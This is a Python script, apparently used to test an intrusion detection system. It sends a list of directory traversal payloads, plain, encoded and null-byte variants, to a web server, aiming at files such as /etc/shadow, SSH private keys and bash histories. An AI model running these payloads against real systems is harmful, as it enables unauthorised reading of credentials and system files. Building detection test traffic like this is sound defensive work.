#!/usr/bin/env python3
"""
IDS-Arovo: Directory Traversal Test Script
============================================
Sends path traversal payloads to access restricted system files.
"""

import sys
import time
import urllib.parse
import http.client

TARGET = sys.argv[1] if len(sys.argv) > 1 else "192.168.56.10"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 80

BANNER = """
╔════════════════════════════════════════════╗
║  📂 IDS-Arovo: Directory Traversal Test    ║
╠════════════════════════════════════════════╣
║  Target: {target}:{port}                ║
╚════════════════════════════════════════════╝
""".format(target=TARGET, port=PORT)

# Path traversal payloads
PAYLOADS = [
    # Basic traversal
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "../../../../../../etc/passwd",
    
    # Encoded
    "..%2F..%2F..%2Fetc%2Fpasswd",
    "..%252F..%252F..%252Fetc%252Fpasswd",
    "%2e%2e/%2e%2e/%2e%2e/etc/passwd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    
    # Null byte
    "../../../etc/passwd%00",
    "../../../etc/passwd%00.html",
    "../../../etc/passwd%00.jpg",
    
    # Windows paths (for testing detection)
    "..\\..\\..\\windows\\system32\\config\\sam",
    "..\\..\\..\\boot.ini",
    "..\\..\\..\\windows\\win.ini",
    
    # Sensitive Linux files
    "../../../etc/shadow",
    "../../../etc/hosts",
    "../../../etc/hostname",
    "../../../etc/ssh/sshd_config",
    "../../../proc/self/environ",
    "../../../proc/version",
    "../../../proc/cmdline",
    "../../../var/log/auth.log",
    "../../../var/log/syslog",
    "../../../root/.bash_history",
    "../../../root/.ssh/id_rsa",
    "../../../home/testuser/.bash_history",
    
    # Application files
    "../../../etc/nginx/nginx.conf",
    "../../../etc/apache2/apache2.conf",
    "../../../etc/mysql/my.cnf",
    
    # Absolute paths
    "/etc/passwd",
    "/etc/shadow",
    "/proc/self/environ",
    "/var/log/auth.log",
]


def send_request(path):
    """Send HTTP GET request to target."""
    try:
        conn = http.client.HTTPConnection(TARGET, PORT, timeout=10)
        conn.request("GET", path)
        response = conn.getresponse()
        status = response.status
        body_len = len(response.read())
        conn.close()
        return status, body_len
    except Exception as e:
        return str(e), 0


def main():
    print(BANNER)
    
    total = len(PAYLOADS) * 2  # 2 vectors per payload
    count = 0
    
    print(f"[*] Loaded {len(PAYLOADS)} directory traversal payloads")
    print(f"[*] Total requests: {total}")
    print()
    
    # Attack 1: Direct path traversal
    print("[1/2] 📂 Direct Path Access...")
    print("─" * 50)
    for i, payload in enumerate(PAYLOADS, 1):
        count += 1
        status, size = send_request(f"/{payload}")
        indicator = "⚠️" if status == 200 and size > 100 else "  "
        print(f"  {indicator} [{count:3d}/{total}] GET /{payload[:40]:<40} => {status} ({size}B)")
        time.sleep(0.2)
    print()
    
    # Attack 2: Parameter-based traversal
    print("[2/2] 📂 Parameter-based Traversal...")
    print("─" * 50)
    for i, payload in enumerate(PAYLOADS, 1):
        count += 1
        encoded = urllib.parse.urlencode({"file": payload})
        status, size = send_request(f"/download?{encoded}")
        indicator = "⚠️" if status == 200 and size > 100 else "  "
        print(f"  {indicator} [{count:3d}/{total}] GET /download?file={payload[:35]:<35} => {status} ({size}B)")
        time.sleep(0.2)
    print()
    
    print("═" * 50)
    print(f"✅ Directory Traversal test complete! ({total} requests sent)")
    print("═" * 50)


if __name__ == "__main__":
    main()
